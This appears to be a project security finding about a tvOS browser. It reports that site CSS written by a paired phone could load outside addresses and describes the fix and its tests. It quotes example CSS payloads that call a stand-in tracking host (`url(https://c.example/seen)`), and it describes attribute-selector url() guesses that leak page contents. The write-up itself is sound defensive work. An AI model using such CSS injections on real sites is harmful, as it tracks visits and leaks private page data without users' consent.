# Hand-written site CSS may load addresses, and a paired phone can write it

Status: fixed (3925fa1f)

Found on 2026-12-03 by the security review of everything since `603f6ef`
([audit](../audits/2026-12-03-review-since-1116.md), L3), low. Read from
the code at main `00282b28`; not run. The phone's command is older than
that review's window; the window changed how the sheet is applied.

## What happens

A site's hand-written CSS is kept as it is typed
(`Packages/BrowserCore/Sources/BrowserCore/SiteStyleRules.swift:128-142`)
and becomes a WebKit user style sheet for that site and its subdomains
(`:185-205`). Nothing checks it for `url(`, `image-set(` or `@import`.

The block lists' CSS may not load an address: SafariConverterLib 4.3.2
refuses such a rule, and the app took that version early because 4.3.1
"let a list's CSS rule make pages load an address of the list author's
choosing". Userscripts, extensions and trusted rules that a phone sends
wait for the TV's question. Site CSS has neither check.

A paired phone saves a site's CSS with one command and no question on the
TV (`Browser/Remote/PhoneAddOns.swift:163-173`, up to 8 KB,
`AddOnCommand.swift:141-145`). A backup the phone restores carries site
CSS too.

## The scenario

A paired phone saves, for a site, `html { background: url(https://c.example/seen) }`,
or one `url()` per guess behind attribute selectors.

- Each visit to that site in the profile then asks `c.example`: its owner
  learns the TV's address and the time. Private tabs get the saved rules
  too ([`remote.md`](../remote.md#add-ons-on-the-phone)), so their visits
  are told as well.
- With selectors the answers tell parts of the page: an attribute's value,
  whether an element is there.
- The CSS stays after the phone is removed in Settings > Phone Remote.

[`privacy.md`](../privacy.md#phone-remote) says a paired phone "cannot
read a page" and is told nothing of a private tab.

A phone can also press Settings' controls and type into the TV's prompts,
so the TV's own CSS field (`Browser/UI/UserscriptsView.swift:281`) gives it
the same. The missing check is the finding, wherever the text comes from.
That a `url()` in such a sheet loads was not run; the block lists' check
and [`engine.md`](../engine.md)'s note on a relative `url()` in an
extension's sheet both rest on it.

## Suggested fix (small)

Refuse site CSS that names `url(`, `image-set(`, `-webkit-image-set(` or
`@import`, with escapes decoded as the converter's check decodes them, in
`add`, in `setCSS` and where the sheets are built, so a restored rule is
left out too. If the owner wants pictures in hand-written CSS, the other
way is to say in `privacy.md` that site CSS can load addresses and that a
paired phone can write it.

## It loads

Run on 2026-12-04 in the tvOS simulator, with the app built from main and
the test of this fix: a stored sheet for the test server's host with
`background-image: url(http://127.0.0.1:8300/site-css/seen?from=stored)`
gave the page that background, and the server logged
`GET /site-css/seen?from=stored` with the page's own address as the
Referer. So the address's owner learns the visit and the page.

## Fix

`SiteStyleRules.loadsAddress` decodes CSS escapes (CSS Syntax 3), lowers
ASCII letters, and refuses a sheet that holds `url(`, `image-set(` (and so
`-webkit-image-set(`), `image(`, `src(` or `@import`. It does not skip
strings or comments, so such a name in a selector, a string or a comment
is refused too: hand-written CSS loses nothing it needs, and skipping them
is how a crafted rule got past the converter's check before 4.3.2. It runs
in three places:

- `add`, the TV's own field: the TV says "This CSS loads a web address
  (url, image-set or @import). Site CSS can't do that.";
- `setCSS`, the phone's save: the TV answers the new notice
  `site-css-loads`, with the same sentence in the panel, and keeps the CSS
  the site had;
- `styleSheetRules` and `styleSheets`, where the sheets are built: a
  stored sheet that loads an address is left out of every page.

### The converter's check, or a rule of our own

- **Reuse SafariConverterLib 4.3.2's `CssInjectionContentValidator`.** One
  check for the lists and for site CSS, already read and tested
  (`CSSAddressTests`), and it would follow upstream's fixes. But it is
  `internal` to the vendored module: reaching it takes a local change to
  vendored code and a way into BrowserCore, which cannot import
  BrowserBlocking, or going through `CosmeticRule`'s error text. It is
  GPL-3.0, so it cannot be copied into BrowserCore, which is MIT. It does
  not name `src(` or `image(`, which WebKit does not load today.
- **A rule of our own (chosen).** About 60 lines in BrowserCore, written
  from the CSS Syntax spec, that refuse any address-loading name after
  escapes are decoded, `src(` and `image(` included. The cost is a second
  scanner. `CSSAddressTests/siteCSSRefusesTheSameForms` runs the lists'
  whole corpus through it, so a form added for the lists is checked for
  site CSS too.

Runner-up: the converter's check, if a later version makes it public.

### Stored CSS: no step, on purpose

The stored format does not change. A sheet with an address that is
already stored stays stored, so Settings and the phone still show it and
the user can change it, and it is left out where the sheets are built.
That one check also covers backups and iCloud, which no store step
reaches. Dropping it would delete text the user typed for nothing: it no
longer reaches a page.

### Tests

- `PageIsolationTests/testStoredSiteCSSThatLoadsAnAddressIsLeftOut` (UI,
  `/site-css`): two stored sheets, a colour and a background from the test
  server. The colour is the barrier. On main it failed: the page reported
  the background `url("http://127.0.0.1:8300/site-css/seen?from=stored")`
  and the server was asked. With the fix: the colour, no background, no
  request. `testAChangeFromThePhoneReachesTheOpenPageAtOnce` still passes.
- `SiteStyleRulesTests` (package): 13 forms refused from the field and the
  phone with the stored CSS unchanged, plain CSS saved, a stored sheet left
  out; `CSSAddressTests`: the lists' corpus through the site CSS check.
- `checkSiteCSSRefusal` in `scripts/remote/e2e-addons.mts`, in the quick
  tier: a control save is saved, `url(` and `@import` are refused with
  `site-css-loads`, the stored CSS is the control's, and the control is
  removed.

### The class

The shared corpus above: any CSS that loads an address in the lists' check
must be refused for site CSS too. Extensions' and userscripts' CSS is
their own code, which comes in only after the TV's question, so it has no
such check.

### Questions for the owner

Answered on 2026-12-04: keep all four as they are. Site CSS applies in
private tabs, a phone's change needs no question on the TV, `url()` stays
refused, and removing a phone leaves its CSS. With addresses refused, the
CSS can only restyle a page. The questions as asked:

1. Should a site's CSS apply in private tabs? Today it does, as hidden
   elements and This Site's choices do. It no longer loads anything, but a
   page can test whether one of its elements is restyled, and a sheet
   unusual enough could tell a private visit apart.
2. Should a phone's change to site CSS need the TV's yes, as add-ons do?
   A phone can also type into the TV's own CSS field through Settings, so
   a question only on the phone's command would not close that path.
3. Does the owner want pictures in hand-written CSS? Then the check would
   allow `url()` and `privacy.md` would say that a paired phone can make
   a site's visits ask an address.
4. Should removing a phone offer to remove the CSS it wrote? Today the
   CSS stays, and the TV does not record which phone wrote it.
